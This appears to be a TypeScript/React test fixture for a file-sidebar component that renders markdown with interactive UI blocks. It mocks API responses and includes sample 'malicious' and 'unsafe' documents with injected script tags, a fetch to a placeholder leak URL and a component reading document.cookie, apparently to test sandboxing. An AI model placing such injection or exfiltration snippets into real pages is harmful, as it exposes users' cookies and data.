import { flushSync } from "react-dom";
import { createRoot } from "react-dom/client";
import { FileSidebar, type FileSelection } from "../src/file-sidebar";
import { MarkdownMessage } from "../src/markdown-message";
import { translator } from "../src/i18n";
import { typographyPreferences } from "../src/typography";
import { appearancePreferences, documentAppearance } from "../src/appearance";
import type { ProjectFile, SessionWorkspace } from "../src/types";
import "../src/style.css";

const fence = (source: string) => "```intelligent-ui\n" + source + "\n```\n";
const button = `export default function Counter(){
  const [count,setCount]=useValue("shared-count",0);
  return <Button label={"Document count: "+count} onClick={()=>setCount(count+1)}/>;
}`;
const mirror = `export default function Mirror(){
  const [count]=useValue("shared-count",0);
  return <Text>{"Shared count: "+count}</Text>;
}`;
const original = "# File document\n\nRead-only original. [Linked file](./linked.ts:4)\n\n" + fence(button) + fence(mirror);
const file = (path: string, content: string, media_type = "text/markdown"): ProjectFile => ({
  path, name: path.split("/").at(-1)!, content, size: content.length,
  kind: "text", media_type, truncated: false,
});
const documents: Record<string, ProjectFile> = {
  "docs/first.md": file("docs/first.md", original),
  "docs/second.md": file("docs/second.md", original),
  "docs/plain.md": file("docs/plain.md", "# Ordinary Markdown\n\nNo interactive blocks.\n\n```js\nconst value = 1;\n```\n"),
  "docs/truncated.md": { ...file("docs/truncated.md", original), truncated: true },
  "docs/malicious.md": file("docs/malicious.md", "# Untrusted document\n\n<script>window.filePwned=true</script>\n\n" +
    fence('export default function Bad(){fetch("https://example.invalid/leak");return <Text>Leaked</Text>}') +
    fence('export default function Bad(){return <Text>{window.document.cookie}</Text>}') +
    fence('export default function Bad( { return <Text>broken</Text> }') +
    fence('export default function Safe(){return <Text>Healthy block survives</Text>}')),
  "docs/unsafe.html": file("docs/unsafe.html", '<h1>HTML remains sandboxed</h1><script>parent.filePwned=true</script><img src="/api/private-image"><iframe src="https://example.invalid/frame"></iframe>', "text/html"),
};
// 仅在滚动条回归中增加合成文件，生产 FileSidebar 仍负责加载和虚拟化。
const treeRows = Math.min(200, Math.max(0, Number(new URLSearchParams(location.search).get("tree-rows")) || 0));
for (let index = 0; index < treeRows; index++) {
  const path = `docs/item-${String(index).padStart(3, "0")}.ts`;
  documents[path] = file(path, `export const item = ${index};`, "text/plain");
}
const requests: string[] = [];
const workspaceChoices: string[] = [];
let directoryError = "";
let directoryTruncated = false;
let pendingFile: { resolve(): void; promise: Promise<void> } | undefined;
const fetchOriginal = window.fetch.bind(window);
window.fetch = async (input, init) => {
  const url = new URL(typeof input === "string" ? input : input instanceof URL ? input : input.url, location.href);
  if (!url.pathname.startsWith("/api/")) return fetchOriginal(input, init);
  requests.push(url.pathname + url.search);
  let data: unknown;
  if (url.pathname.endsWith("/file")) {
    const path = url.searchParams.get("path")!;
    const value = documents[path] ?? file(path, "linked source", "text/plain");
    await pendingFile?.promise;
    init?.signal?.throwIfAborted();
    data = structuredClone(value);
  } else if (url.pathname.endsWith("/files")) {
    if (directoryError) return new Response(JSON.stringify({ error: directoryError }), { status: 503, headers: { "Content-Type": "application/json" } });
    const directory = url.searchParams.get("path") || ".";
    data = { path: directory, entries: directory === "." ? [{ path: "docs", name: "docs", kind: "directory" }] : Object.keys(documents).map(path => ({ path, name: path.split("/").at(-1), kind: "file" })), truncated: directoryTruncated };
  } else if (url.pathname.endsWith("/upload")) {
    return new Response(JSON.stringify({ error: "Fixture upload rejected" }), { status: 403, headers: { "Content-Type": "application/json" } });
  } else if (url.pathname.includes("/git")) {
    data = { available: false, files: [], commits: [], branches: [] };
  } else {
    throw Error("Unexpected API request " + url.pathname);
  }
  return new Response(JSON.stringify(data), { headers: { "Content-Type": "application/json" } });
};

const root = createRoot(document.getElementById("root")!);
let state = {
  serverIdentity: "fixture-server",
  accountID: "fixture-account",
  project: { id: "fixture-project", name: "Fixture files", archived: false, shared_chats: false },
  chatID: "fixture-chat" as string | undefined,
  workspace: { path: "/fixture/workspace", kind: "main", available: true } as SessionWorkspace | undefined,
  workspaces: undefined as SessionWorkspace[] | undefined,
  workspaceError: undefined as string | undefined,
  active: true,
};
let selection: FileSelection | null = null;
let request = 0;
let mounted = true;
let chatVisible = false;
function open(path: string) {
  selection = { target: { path }, request: ++request, scope: "fixture-selection" };
  show();
}
function show() {
  flushSync(() => root.render(<div style={{ display: "flex", height: "100vh" }}>
    {chatVisible && <section aria-label="Independent chat" style={{ width: 400 }}>
      <MarkdownMessage intelligentUI={{ enabled: true, scopeId: "fixture-chat-answer", allowEOFClose: true, locale: "en" }}>
        {fence(button.replace("Document count:", "Chat count:"))}
      </MarkdownMessage>
    </section>}
    {mounted && <FileSidebar {...state} width={800} mobileOpen={false} selection={selection}
      locale="en" t={translator("en")} theme="light"
      onSelectWorkspace={path => { workspaceChoices.push(path); state.workspace = state.workspaces?.find(item => item.path === path); show(); }} onRefreshWorkspace={() => {}}
      onOpen={({ path }) => open(path)} onClose={() => { state.active = false; show(); }}
      onResize={() => {}} onClear={() => { selection = null; show(); }} />}
  </div>));
}
Object.assign(window, { fileFixture: {
  original, button, requests, workspaceChoices,
  directory(error = "", truncated = false) { directoryError = error; directoryTruncated = truncated; },
  typography: typographyPreferences(), appearance: appearancePreferences(),
  theme(value: "light" | "dark") {
    document.documentElement.dataset.theme = value;
    documentAppearance().setTheme(value);
  },
  open,
  update(patch: Partial<typeof state>) { state = { ...state, ...patch }; show(); },
  content(path: string, content: string) { documents[path] = file(path, content); },
  mounted(value: boolean) { mounted = value; show(); },
  chat(value: boolean) { chatVisible = value; show(); },
  hold() {
    let resolve!: () => void;
    const promise = new Promise<void>((done) => { resolve = done; });
    pendingFile = { promise, resolve };
  },
  release() { pendingFile?.resolve(); pendingFile = undefined; },
} });
documentAppearance().setTheme("light");
open(new URLSearchParams(location.search).get("file") || "docs/first.md");
